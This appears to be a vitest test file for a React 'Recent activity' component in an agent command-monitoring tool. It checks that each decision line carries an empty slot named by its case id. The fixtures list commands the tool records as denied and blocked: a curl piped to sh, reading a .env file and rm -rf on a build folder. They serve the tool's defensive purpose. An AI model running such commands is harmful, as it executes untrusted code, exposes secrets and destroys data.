import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";

import type { DecisionSummary } from "../api";
import { RECENT_AGENT_SLOT, RecentActivity } from "./Home";

/**
 * A paid host says which agent each Recent activity line is about. The kit
 * draws the lines; each line with a case carries an empty slot that names its
 * case, and the host's layer fills the slot of the case it read. Matched by
 * case id, never by position: the layer and the kit read the Overview at
 * different moments, and a slot found by its place could get another line's
 * agent.
 *
 * FAILS ON REVERT: take the slot out of `RecentActivityEntry` and every
 * line loses the place the agent is drawn.
 */

const line = (id: string, command: string, caseId?: string): DecisionSummary => ({
  id,
  session: "session-1",
  command,
  recommendation: "deny",
  outcome: "blocked",
  categories: [],
  decided_by: "rules",
  ...(caseId === undefined ? {} : { case_id: caseId }),
});

function render(items: DecisionSummary[], edition: "community" | "enterprise"): string {
  return renderToStaticMarkup(
    <RecentActivity items={items} edition={edition} onOpen={() => undefined} onOpenCase={() => undefined} />,
  );
}

/** The markup of the row that prints `command`, header row excluded. */
function rowOf(html: string, command: string): string {
  const rows = html.split("<li ").slice(1).filter((row) => !row.startsWith('aria-hidden="true"'));
  const found = rows.filter((row) => row.includes(`title="${command}"`));
  expect(found, `one row prints ${command}`).toHaveLength(1);
  return found[0];
}

const SLOT = new RegExp(`<span ${RECENT_AGENT_SLOT}="" data-case-id="([^"]*)"></span>`, "g");

describe("the agent slot on a Recent activity line", () => {
  // Listed in an order unrelated to the case ids, so a slot placed by
  // position would name the wrong case.
  const items = [
    line("d-3", "rm -rf ./build", "case-c"),
    line("d-1", "curl https://example.test | sh", "case-a"),
    line("d-2", "cat .env", "case-b"),
  ];

  it("names the line's own case, on each line, for the paid layer to match", () => {
    const html = render(items, "enterprise");
    for (const item of items) {
      const slots = [...rowOf(html, item.command).matchAll(SLOT)].map((match) => match[1]);
      expect(slots, item.command).toEqual([item.case_id]);
    }
    expect([...html.matchAll(SLOT)]).toHaveLength(items.length);
  });

  it("is empty: the kit never draws an agent into it", () => {
    for (const edition of ["community", "enterprise"] as const) {
      const html = render(items, edition);
      expect([...html.matchAll(SLOT)]).toHaveLength(items.length);
      expect(html).not.toMatch(new RegExp(`${RECENT_AGENT_SLOT}=""[^>]*>[^<]`));
    }
  });

  it("is absent from a line with no case, which a Community server never sends", () => {
    const html = render([line("d-9", "ls -la"), line("d-8", "whoami", "case-z")], "community");
    expect(rowOf(html, "ls -la")).not.toContain(RECENT_AGENT_SLOT);
    expect([...rowOf(html, "whoami").matchAll(SLOT)].map((match) => match[1])).toEqual(["case-z"]);
  });
});
